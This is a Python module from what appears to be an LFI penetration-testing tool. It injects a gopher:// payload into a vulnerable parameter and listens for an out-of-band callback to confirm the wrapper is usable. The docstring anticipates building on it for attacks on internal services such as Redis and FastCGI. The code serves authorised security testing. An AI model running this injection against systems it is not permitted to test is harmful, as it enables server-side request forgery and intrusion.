# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from urllib.parse import quote

from lib.techniques.base import BaseTechnique, Finding
from lib.logger import random_string


class GopherTechnique(BaseTechnique):
    """Gopher wrapper (gopher://) detection via OOB callback.

    Injects ``gopher://<callback_host>:<port>/...`` into the vulnerable
    parameter.  If the local listener receives a TCP connection, the
    gopher:// wrapper is confirmed as available on the target.

    Requires ``allow_url_include=On`` on the target.  Kept as a
    standalone technique so future modules can build on gopher://
    for internal-service exploitation (Redis, FastCGI, etc.).
    """

    technique_id = 'GOPHER'
    technique_name = 'gopher:// wrapper detection'

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        result = self._test_gopher(
            parts, injection_index, http_method, param_name)
        if result == 'Q':
            return 'Q'
        if isinstance(result, Finding):
            return result

        return None

    def _test_gopher(self, parts, idx, http_method, param_name):
        cfg = self.config

        if not hasattr(self, '_gopher_callback_host'):
            from lib.oob_server import resolve_callback_host
            self._gopher_callback_host = resolve_callback_host(
                cfg, self.logger)
        callback_host = self._gopher_callback_host

        if not callback_host:
            return None

        msg = "testing gopher:// wrapper via out-of-band callback"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        marker = random_string()

        from lib.oob_server import start_oob_server
        server = start_oob_server(
            cfg, self.logger, timeout=cfg.callback_timeout)
        if not server:
            return None

        http_req = (f'GET /bttea_gopher_{marker} HTTP/1.0\r\n'
                    f'Host: {callback_host}\r\n\r\n')
        payload = (f'gopher://{callback_host}:{server.port}'
                   f'/_{quote(http_req)}')

        self.logger.debug(
            f"OOB listener on port {server.port}, "
            f"gopher payload: {payload}")

        resp, _ = self._inject_payload(payload, idx, parts, http_method)
        if resp == 'Q':
            server.stop()
            return 'Q'

        self.logger.info(
            f"waiting {cfg.callback_timeout}s for gopher callback...")

        hit = server.check(marker)
        server.stop()

        if hit:
            self.logger.info(
                f"{http_method} parameter '{param_name}' — "
                f"gopher:// wrapper is available! The target server "
                f"made an outbound gopher request to our callback.",
                bold=True)
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='gopher:// wrapper',
                payload=payload,
                move=0,
            )

        self.logger.info("no gopher callback received within timeout")
        return None
